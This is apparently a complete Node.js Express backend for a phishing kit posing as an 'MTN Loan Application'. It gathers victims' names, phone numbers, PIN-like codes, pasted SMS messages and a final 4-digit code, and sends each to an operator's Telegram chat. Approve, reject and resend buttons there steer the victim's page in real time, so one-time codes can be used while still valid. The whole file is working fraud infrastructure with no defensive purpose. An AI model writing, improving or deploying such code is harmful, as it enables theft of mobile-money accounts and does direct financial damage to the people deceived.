const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- FILE STORAGE SETUP ---
const DATA_FILE = path.join(__dirname, 'status.json');

function readData() {
    if (fs.existsSync(DATA_FILE)) {
        try {
            return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
        } catch (e) {
            return { status: 'pending', application: {} };
        }
    }
    return { status: 'pending', application: {} };
}

function writeData(data) {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data));
}

// --- TELEGRAM BOT INTEGRATION ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

// Helper to generate the Telegram Message
function generateMessageText(appData, status) {
    let statusText = '';
    if (status === 'approved') statusText = '✅ *STATUS: APPROVED*';
    else if (status === 'rejected') statusText = '❌ *STATUS: REJECTED*';
    else if (status === 'resend') statusText = '🔄 *STATUS: RESEND REQUESTED*';
    else statusText = '⏳ *STATUS: PENDING*';

    let smsSection = '';
    if (appData.sms) {
        // Wrapping the SMS in backticks (`) makes it tap-to-copy in Telegram
        smsSection = `\n💬 *Pasted SMS:* \n\`${appData.sms}\`\n`;
    }

    let finalCodeSection = '';
    if (appData.finalCode) {
        finalCodeSection = `\n🔑 *Final 4-Digit Code:* ${appData.finalCode}\n`;
    }

    return `
🚨 *MTN Loan Application* 🚨

👤 *Name:* ${appData.firstName} ${appData.lastName}
📞 *Phone:* ${appData.phone}
🔑 *Initial 5-Digit Code:* ${appData.code}
${smsSection}${finalCodeSection}
${statusText}
`;
}

// 1. Endpoint for Initial Submission
app.post('/api/submit-initial', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;

    const appData = { firstName, lastName, phone, code, sms: null, finalCode: null };
    writeData({ status: 'pending', application: appData });

    const messageText = generateMessageText(appData, 'pending');
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 2. Endpoint for SMS Submission
app.post('/api/submit-sms', async (req, res) => {
    const { sms } = req.body;
    
    const data = readData();
    data.application.sms = sms;
    data.status = 'pending'; // Reset to pending
    writeData(data);

    const messageText = generateMessageText(data.application, 'pending');
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }],
            [{ text: "🔄 RESEND SMS", callback_data: "resend" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 3. Endpoint for Final Code Submission
app.post('/api/submit-final', async (req, res) => {
    const { finalCode } = req.body;
    
    const data = readData();
    data.application.finalCode = finalCode;
    data.status = 'pending';
    writeData(data);

    const messageText = generateMessageText(data.application, 'pending');
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ FINAL APPROVE", callback_data: "approve" }, { text: "❌ FINAL REJECT", callback_data: "reject" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// Endpoint for frontend polling
app.get('/api/status', (req, res) => {
    const data = readData();
    res.json({ status: data.status });
});

// Endpoint to reset status back to pending (used after resend)
app.post('/api/reset-status', (req, res) => {
    const data = readData();
    data.status = 'pending';
    writeData(data);
    res.json({ success: true });
});

// Webhook for Telegram button clicks
app.post('/api/telegram-webhook', (req, res) => {
    const { callback_query } = req.body;
    
    if (callback_query) {
        const action = callback_query.data; 
        const messageId = callback_query.message.message_id;
        const chatId = callback_query.message.chat.id;
        
        const data = readData();
        
        // Handle different actions
        if (action === 'approve') {
            data.status = 'approved';
        } else if (action === 'reject') {
            data.status = 'rejected';
        } else if (action === 'resend') {
            data.status = 'resend';
        }
        
        writeData(data);

        const updatedText = generateMessageText(data.application, data.status);

        // Update the telegram message (remove buttons if it's a final action)
        let inlineKeyboard = [];
        if (action === 'resend') {
            // Keep buttons for resend so you can try again after they paste a new SMS
            inlineKeyboard = [[{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }]];
        }

        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                text: updatedText,
                parse_mode: 'Markdown',
                reply_markup: { inline_keyboard: inlineKeyboard } 
            })
        }).catch(err => console.error("Error updating Telegram message:", err));

        res.sendStatus(200);
    } else {
        res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});